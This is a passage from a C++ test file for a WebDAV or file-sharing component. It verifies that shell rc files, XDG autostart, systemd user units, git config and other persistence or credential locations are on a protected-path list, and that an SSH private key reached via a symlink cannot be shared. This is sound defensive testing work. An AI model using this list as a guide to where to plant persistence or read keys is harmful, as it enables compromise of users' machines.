          has(home / ".local" / "share" / "dbus-1" / "services") && has(home / ".config" / "plasma-workspace" / "shutdown") &&
          has(home / ".local" / "share" / "flatpak" / "overrides"));
    {   // $ZDOTDIR moves zsh's rc files.
        setenv("ZDOTDIR", (tmp / "zdot").c_str(), 1);
        const auto z = share_protected_paths(root, tmp / "bin", tmp / "ui");
        unsetenv("ZDOTDIR");
        for (const char* f : {".zshrc", ".zshenv", ".zprofile", ".zlogin", ".zlogout"})
            CHECK(std::find(z.begin(), z.end(), tmp / "zdot" / f) != z.end());
    }
    if (const char* x = std::getenv("XDG_CONFIG_HOME")) CHECK(has(fs::weakly_canonical(fs::path(x) / "quince")));
    {   // $XDG_CONFIG_HOME and $XDG_DATA_HOME are honoured: Git reads $XDG_CONFIG_HOME/git/config.
        const std::string cfg = std::getenv("XDG_CONFIG_HOME") ? std::getenv("XDG_CONFIG_HOME") : "";
        const std::string data = std::getenv("XDG_DATA_HOME") ? std::getenv("XDG_DATA_HOME") : "";
        setenv("XDG_CONFIG_HOME", (tmp / "xdg").c_str(), 1);
        setenv("XDG_DATA_HOME", (tmp / "xdgdata").c_str(), 1);
        const auto with_xdg = share_protected_paths(root, tmp / "bin", tmp / "ui");
        if (cfg.empty()) unsetenv("XDG_CONFIG_HOME"); else setenv("XDG_CONFIG_HOME", cfg.c_str(), 1);
        if (data.empty()) unsetenv("XDG_DATA_HOME"); else setenv("XDG_DATA_HOME", data.c_str(), 1);
        auto in = [&](const fs::path& p) { return std::find(with_xdg.begin(), with_xdg.end(), p) != with_xdg.end(); };
        CHECK(in(tmp / "xdg" / "git") && in(tmp / "xdg" / "autostart") && in(tmp / "xdg" / "systemd" / "user") &&
              in(tmp / "xdg" / "environment.d") && in(tmp / "xdgdata" / "applications") && in(home / ".config" / "git"));
        CHECK(in(tmp / "xdg" / "plasma-workspace" / "env") && in(tmp / "xdg" / "autostart-scripts") && in(tmp / "xdg" / "fish") &&
              in(tmp / "xdgdata" / "flatpak" / "exports"));
        CHECK(in(tmp / "xdg" / "systemd" / "user.control") && in(tmp / "xdg" / "plasma-workspace" / "shutdown") &&
              in(tmp / "xdgdata" / "systemd" / "user") && in(tmp / "xdgdata" / "dbus-1" / "services") &&
              in(tmp / "xdgdata" / "flatpak" / "overrides"));
        CHECK(!share_path_allowed((tmp / "xdg" / "git" / "config").string(), tmp, ShareUse::Entry, with_xdg));
        CHECK(share_path_allowed((tmp / "xdg" / "notes.txt").string(), tmp, ShareUse::Entry, with_xdg));
    }
    if (const char* x = std::getenv("XDG_RUNTIME_DIR")) CHECK(has(fs::weakly_canonical(fs::path(x) / "quince")));
    CHECK(share_final_allowed((tmpA / "f").string(), tmpA, ShareUse::Entry, {}) &&
          !share_final_allowed((tmpB / "f").string(), tmpA, ShareUse::Entry, {}) &&
          !share_final_allowed(tmpA.string(), tmpA, ShareUse::Tree, {prot}));
    CHECK(!share_path_allowed((tmpA / "keys" / "id_ed25519").string(), tmpA, ShareUse::Entry, {}));   // via the symlink

    fs::remove_all(tmp);
    std::cout << "wsmac_webdav_tests passed\n";
    return 0;
}
